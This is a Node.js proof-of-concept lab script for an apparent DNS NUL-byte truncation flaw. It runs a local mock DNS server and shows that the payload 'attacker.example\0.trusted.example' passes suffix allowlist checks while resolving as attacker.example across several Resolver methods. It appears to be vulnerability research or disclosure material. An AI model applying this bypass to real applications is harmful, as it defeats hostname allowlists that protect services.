import dgram from 'node:dgram';
import dns from 'node:dns';
import dnsPromises from 'node:dns/promises';

// Minimal RFC 1035 DNS packet parser + responder on 127.0.0.1 (no external network traffic).
function parseQname(buf, offset) {
  const labels = [];
  let i = offset;
  while (i < buf.length) {
    const len = buf[i++];
    if (len === 0) break;
    labels.push(buf.subarray(i, i + len).toString('latin1'));
    i += len;
  }
  const qtype = buf.readUInt16BE(i);
  const qclass = buf.readUInt16BE(i + 2);
  return { qname: labels.join('.'), qtype, qclass, questionEnd: i + 4 };
}

function encodeDnsName(name) {
  const parts = name.split('.').filter(Boolean);
  const chunks = [];
  for (const p of parts) {
    const b = Buffer.from(p, 'ascii');
    chunks.push(Buffer.from([b.length]), b);
  }
  chunks.push(Buffer.from([0]));
  return Buffer.concat(chunks);
}

function buildDnsResponse(queryBuf, parsed) {
  const { qname, qtype, qclass, questionEnd } = parsed;
  const header = Buffer.alloc(12);
  queryBuf.copy(header, 0, 0, 2); // Transaction ID
  header.writeUInt16BE(0x8180, 2); // QR=1, RD=1, RA=1, RCODE=0 (NOERROR)
  header.writeUInt16BE(1, 4);      // QDCOUNT = 1
  header.writeUInt16BE(1, 6);      // ANCOUNT = 1
  header.writeUInt16BE(0, 8);      // NSCOUNT = 0
  header.writeUInt16BE(0, 10);     // ARCOUNT = 0

  const question = queryBuf.subarray(12, questionEnd);

  let rdata;
  if (qtype === 1) {
    // A record
    const ip = qname === 'attacker.example' ? [203, 0, 113, 42] : [198, 51, 100, 10];
    rdata = Buffer.from(ip);
  } else if (qtype === 12) {
    // PTR record
    rdata = encodeDnsName('attacker-ptr.example');
  } else if (qtype === 16) {
    // TXT record
    const txt = Buffer.from(`wire-qname=${qname}`, 'ascii');
    rdata = Buffer.concat([Buffer.from([txt.length]), txt]);
  } else {
    header.writeUInt16BE(0, 6); // ANCOUNT = 0
    return Buffer.concat([header, question]);
  }

  const answer = Buffer.alloc(12 + rdata.length);
  answer.writeUInt16BE(0xc00c, 0);        // Name pointer to offset 12
  answer.writeUInt16BE(qtype, 2);         // TYPE
  answer.writeUInt16BE(qclass, 4);        // CLASS
  answer.writeUInt32BE(60, 6);            // TTL
  answer.writeUInt16BE(rdata.length, 10); // RDLENGTH
  rdata.copy(answer, 12);

  return Buffer.concat([header, question, answer]);
}

const server = dgram.createSocket('udp4');
const receivedQueries = [];

server.on('message', (msg, rinfo) => {
  const parsed = parseQname(msg, 12);
  receivedQueries.push({
    wireQname: parsed.qname,
    qtype: parsed.qtype,
    wireQnameHex: Buffer.from(parsed.qname, 'latin1').toString('hex'),
  });
  const resp = buildDnsResponse(msg, parsed);
  server.send(resp, rinfo.port, rinfo.address);
});

await new Promise((resolve) => server.bind(0, '127.0.0.1', resolve));
const { port } = server.address();

console.log(`=== Lab 2: CVE-2026-105482 DNS NUL-Byte Truncation ===`);
console.log(`Runtime: Node.js ${process.version} on ${process.platform}/${process.arch}`);
console.log(`Local mock UDP DNS server listening on 127.0.0.1:${port}\n`);

const payload = 'attacker.example\u0000.trusted.example';
const endsWithCheck = payload.endsWith('.trusted.example');
const suffixRegexCheck = /\.trusted\.example$/.test(payload);
console.log(`[Allowlist check] payload=${JSON.stringify(payload)} length=${payload.length}`);
console.log(`  payload.endsWith('.trusted.example') -> ${endsWithCheck}`);
console.log(`  /\\.trusted\\.example$/.test(payload)  -> ${suffixRegexCheck}\n`);

const results = [];

async function testCase(label, fn) {
  const beforeCount = receivedQueries.length;
  try {
    const value = await fn();
    const newQueries = receivedQueries.slice(beforeCount);
    const entry = { label, outcome: 'RESOLVED', value, wireQueriesSent: newQueries };
    results.push(entry);
    console.log(`[${label}] -> RESOLVED`);
    console.log(`  result: ${JSON.stringify(value)}`);
    console.log(`  wireQueriesSent: ${JSON.stringify(newQueries)}`);
  } catch (err) {
    const newQueries = receivedQueries.slice(beforeCount);
    const entry = {
      label,
      outcome: 'REJECTED',
      error: { name: err.name, code: err.code, message: err.message },
      wireQueriesSent: newQueries,
    };
    results.push(entry);
    console.log(`[${label}] -> REJECTED`);
    console.log(`  error: ${err.code} (${err.name}): ${err.message}`);
    console.log(`  wireQueriesSent: ${JSON.stringify(newQueries)}`);
  }
}

const pResolver = new dnsPromises.Resolver();
pResolver.setServers([`127.0.0.1:${port}`]);

const cbResolver = new dns.Resolver();
cbResolver.setServers([`127.0.0.1:${port}`]);

// 1. Control: benign trusted hostname
await testCase('Control: promises.Resolver#resolve4("app.trusted.example")', () =>
  pResolver.resolve4('app.trusted.example'),
);

// 2. CVE-2026-105482: promises.Resolver#resolve4 with embedded NUL
await testCase('Attack 1: promises.Resolver#resolve4("attacker.example\\0.trusted.example")', () =>
  pResolver.resolve4(payload),
);

// 3. CVE-2026-105482: promises.Resolver#resolveTxt with embedded NUL
await testCase('Attack 2: promises.Resolver#resolveTxt("attacker.example\\0.trusted.example")', () =>
  pResolver.resolveTxt(payload),
);

// 4. CVE-2026-105482: callback dns.Resolver#resolve4 with embedded NUL
await testCase('Attack 3: callback dns.Resolver#resolve4("attacker.example\\0.trusted.example")', () =>
  new Promise((resolve, reject) => {
    cbResolver.resolve4(payload, (err, addrs) => (err ? reject(err) : resolve(addrs)));
  }),
);

// 5. CVE-2026-105482: promises.Resolver#reverse with embedded NUL (non-loopback IP hits mock UDP DNS)
await testCase('Attack 4: promises.Resolver#reverse("203.0.113.42\\0.ignored")', () =>
  pResolver.reverse('203.0.113.42\u0000.ignored'),
);

// 6. CVE-2026-105482: Resolver#setLocalAddress with embedded NUL
await testCase('Attack 5: Resolver#setLocalAddress("127.0.0.1\\0.ignored")', async () => {
  const r = new dnsPromises.Resolver();
  r.setLocalAddress('127.0.0.1\u0000.ignored');
  return 'setLocalAddress accepted without error';
});

// 7. Contrast: dns.promises.lookup (already patched by CVE-2026-48930 in v24.17.0)
await testCase('Contrast: dns.promises.lookup("attacker.example\\0.trusted.example")', () =>
  dnsPromises.lookup(payload),
);

server.close();

console.log('\n=== JSON SUMMARY ===');
console.log(JSON.stringify(results, null, 2));
